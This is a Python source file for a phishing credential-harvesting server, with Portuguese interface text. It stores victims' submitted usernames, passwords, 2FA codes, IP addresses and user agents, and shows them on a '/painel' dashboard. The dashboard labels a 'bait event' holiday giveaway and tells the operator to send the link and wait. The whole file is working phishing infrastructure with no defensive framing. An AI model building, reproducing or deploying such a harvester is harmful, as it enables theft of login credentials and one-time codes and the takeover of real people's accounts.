
import http.server, json, os, datetime, urllib.parse

BASE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(BASE, "data.json")

def load():
    try:
        with open(DATA, encoding="utf-8") as f: return json.load(f)
    except: return []
def save(records):
    with open(DATA, "w", encoding="utf-8") as f: json.dump(records, f, ensure_ascii=False, indent=2)

class H(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/" or self.path.startswith("/?"):
            self.path = "/index.html"
        if self.path == "/painel":
            self.serve_painel()
            return
        return super().do_GET()
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", "ignore")
        params = urllib.parse.parse_qs(body)
        def first(k): return params.get(k, [""])[0]
        records = load()
        records.append({
            "time": datetime.datetime.now().strftime("%d/%m/%Y %H:%M:%S"),
            "type": first("type"),
            "username": first("username"),
            "password": first("password"),
            "code": first("code"),
            "ip": self.client_address[0],
            "user_agent": self.headers.get("User-Agent", ""),
        })
        save(records)
        self.send_response(200); self.send_header("Content-Type","application/json"); self.end_headers()
        self.wfile.write(b'{"ok":true}')
    def serve_painel(self):
        records = load()
        rows = ""
        for r in reversed(records):
            rows += f"<tr><td>{r.get('time','')}</td><td>{r.get('type','')}</td><td>{r.get('username','')}</td><td>{r.get('password','')}</td><td>{r.get('code','')}</td><td>{r.get('ip','')}</td></tr>"
        if not rows: rows = '<tr><td colspan="6" style="text-align:center;color:#888">Nenhum acesso ainda. Envie o link e aguarde.</td></tr>'
        html = f"""<!DOCTYPE html><html lang="pt-BR"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Painel - Réveillon Sua Praia</title>
<style>body{{font-family:Arial;background:#111;color:#fff;margin:0;padding:20px}}h1{{color:#e1306c}}table{{width:100%;border-collapse:collapse;background:#222}}th,td{{padding:10px;border:1px solid #444;text-align:left}}th{{background:#e1306c}}button{{background:#e1306c;color:#fff;border:0;padding:10px 16px;border-radius:8px;cursor:pointer}}</style></head>
<body><h1>Painel de Acessos</h1><p>Evento isca: VALE ENCANTADO NATAL - CORTESIA</p><button onclick="location.reload()">Atualizar</button><br><br>
<table><tr><th>Hora</th><th>Tipo</th><th>Usuário</th><th>Senha</th><th>Código 2FA</th><th>IP</th></tr>{rows}</table></body></html>"""
        b = html.encode()
        self.send_response(200); self.send_header("Content-Type","text/html; charset=utf-8"); self.send_header("Content-Length",str(len(b))); self.end_headers(); self.wfile.write(b)

if __name__ == "__main__":
    os.chdir(BASE)
    print("Servidor rodando em http://localhost:8000")
    print("Pagina da isca: http://localhost:8000/")
    print("Painel: http://localhost:8000/painel")
    import os as _os
    _port = int(_os.environ.get("PORT", "8000"))
    print(f"Servidor rodando em http://localhost:{_port}")
    print(f"Painel: http://localhost:{_port}/painel")
    http.server.HTTPServer(("0.0.0.0", _port), H).serve_forever()
